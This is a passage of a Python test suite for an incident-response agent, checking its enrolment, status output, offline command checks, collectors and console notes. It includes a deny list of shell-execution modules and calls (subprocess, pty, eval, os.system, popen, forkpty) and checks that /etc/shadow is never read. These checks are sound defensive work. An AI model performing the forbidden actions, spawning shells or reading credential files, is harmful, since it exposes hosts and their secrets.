            mods |= {a.name.split(".")[0] for a in n.names}
        if isinstance(n, ast.ImportFrom) and n.module:
            mods.add(n.module.split(".")[0])
    assert not mods & {"subprocess", "pty", "ctypes", "multiprocessing", "commands", "pexpect", "shlex", "pickle", "marshal", "importlib", "runpy"}, mods
    for n in ast.walk(tree):
        if isinstance(n, ast.Call):
            f = n.func
            if isinstance(f, ast.Name):
                assert f.id not in {"eval", "exec", "compile", "__import__", "execfile"}, f.id
            if isinstance(f, ast.Attribute):
                assert f.attr not in {"system", "popen", "fork", "forkpty", "startfile", "Popen", "check_output"} and not f.attr.startswith(("exec", "spawn")), f.attr


def test_the_built_file_never_names_the_shadow_file_except_to_say_it_is_not_read(built):
    lines = [ln for ln in open(built._path).read().splitlines() if "shadow" in ln.lower()]
    assert all(("never" in ln.lower() or "NOT" in ln or "not" in ln.lower() or "#" in ln or '"""' in ln) for ln in lines), lines
    assert "/etc/shadow\")" not in open(built._path).read() and "'/etc/shadow'" not in open(built._path).read()


VECT = json.load(open(os.path.join(BACKEND, "tests", "cmdline_redaction_vectors.json")))["cases"]


@pytest.mark.parametrize("case", VECT, ids=[c["why"][:50] for c in VECT])
def test_the_built_files_redaction_passes_the_shared_vectors(built, case):
    assert built.redact_cmdline(case["in"]) == case["out"]


# ------------------------------------------------------------------ the command line
def write_cfg(world, **over):
    d = dict(server="http://127.0.0.1:1", allow_insecure_http=True, state_dir=str(world.tmp / "state"), enabled_actions=["collect_triage"],
             pinned_keys=[{"key_id": world.signer.key_id, "public_b64": base64.b64encode(world.signer.public).decode()}])
    d.update(over)
    return cfgfile(world.tmp, **d)


def test_status_prints_the_configuration_and_no_secret(world, built, capsys):
    os.makedirs(world.cfg["state_dir"], exist_ok=True)
    built.write_private(os.path.join(world.cfg["state_dir"], "identity.json"), json.dumps({"agent_id": "ag-x", "api_key": "TOPSECRETKEY"}))
    assert built.main(["--config", write_cfg(world), "--status"]) == 0
    out = capsys.readouterr().out
    d = json.loads(out)
    assert d["enrolled_as"] == "ag-x" and d["enabled_actions"] == ["collect_triage"] and d["pinned_key_ids"] == [world.signer.key_id] and "TOPSECRETKEY" not in out


def test_check_command_says_offline_whether_a_command_would_be_obeyed_and_runs_nothing(world, built, capsys, monkeypatch):
    os.makedirs(world.cfg["state_dir"], exist_ok=True)
    built.write_private(os.path.join(world.cfg["state_dir"], "identity.json"), json.dumps({"agent_id": AGENT, "api_key": "k"}))
    monkeypatch.setattr(built, "COLLECTORS", {})
    f = world.tmp / "cmd.json"
    f.write_text(json.dumps(world.command(["tmp"], now=int(time.time()))))
    assert built.main(["--config", write_cfg(world), "--check-command", str(f)]) == 0
    assert json.loads(capsys.readouterr().out) == {"would_obey": True, "reason": "", "sections": ["tmp"]}
    f.write_text(json.dumps(world.command(["tmp"], agent="ag-other", now=int(time.time()))))
    assert built.main(["--config", write_cfg(world), "--check-command", str(f)]) == 2
    assert json.loads(capsys.readouterr().out)["reason"] == "wrong_agent"
    assert built.main(["--config", write_cfg(world, enabled_actions=[]), "--check-command", str(f)]) == 2


def test_a_not_enrolled_host_will_not_start_and_says_how(world, built, capsys):
    assert built.main(["--config", write_cfg(world), "--once"]) == 1
    assert "--enroll" in capsys.readouterr().err


def test_enrolment_stores_the_credential_privately_and_refuses_a_second_without_force(world, built, monkeypatch):
    class T(object):
        def __init__(self, cfg, ident):
            pass

        def post(self, path, body, auth=True):
            assert path == "/v1/enroll" and body["token"] == "enr_X" and auth is False
            return 200, {"agent_id": "ag-new", "api_key": "KEY123"}
    monkeypatch.setattr(built, "Transport", T)
    cfg = built.load_config(write_cfg(world))
    assert built.enroll(cfg, "enr_X") == "ag-new"
    p = os.path.join(cfg["state_dir"], "identity.json")
    assert json.load(open(p)) == {"agent_id": "ag-new", "api_key": "KEY123"} and oct(os.stat(p).st_mode & 0o777) == "0o600"
    with pytest.raises(built.ConfigError, match="already has"):
        built.enroll(cfg, "enr_X")
    assert built.enroll(cfg, "enr_X", force=True) == "ag-new"
    monkeypatch.setattr(built.Transport, "post", lambda self, *a, **k: (401, {}), raising=False)
    T.post = lambda self, *a, **k: (401, {})
    with pytest.raises(built.ConfigError, match="refused"):
        built.enroll(cfg, "enr_X", force=True)


def test_collect_reads_this_host_offline_and_sends_nothing(world, built, capsys):
    assert built.main(["--config", write_cfg(world), "--collect", "tmp,accounts"]) == 0
    out = capsys.readouterr().out
    assert "tmp" in out and "accounts" in out and "rows" in out
    assert built.main(["--config", write_cfg(world), "--collect", "shadow"]) == 1


def test_version_needs_no_configuration(built, capsys):
    assert built.main(["--version"]) == 0 and capsys.readouterr().out.startswith("kavach-responder ")


def test_the_notes_the_console_hides_as_repeats_are_exactly_the_static_ones_the_collectors_send(built, host):
    """frontend respcmd.js STATIC_HOST_NOTES: a collector note NOT listed there is shown to people, so a new static note must be added (or it is shown twice)"""
    js = open(os.path.join(ROOT, "frontend", "public", "respcmd.js")).read()
    listed = re.findall(r"'([^']+)'", re.search(r"STATIC_HOST_NOTES = \[(.*?)\]", js).group(1))
    sent = set()
    for name, fn in built.COLLECTORS.items():
        _, _, note = fn(host, 2000, time.time() + 30)
        if note:
            sent.add(note)
    static = [n for n in sent if not re.search(r"\d|could not|no processes|no login", n)]
    for n in static:
        assert any(n.lower().startswith(p) for p in listed), "the console would show this note twice: " + n
    for p in listed:
        assert any(n.lower().startswith(p) for n in sent), "listed as static but no collector sends it any more: " + p
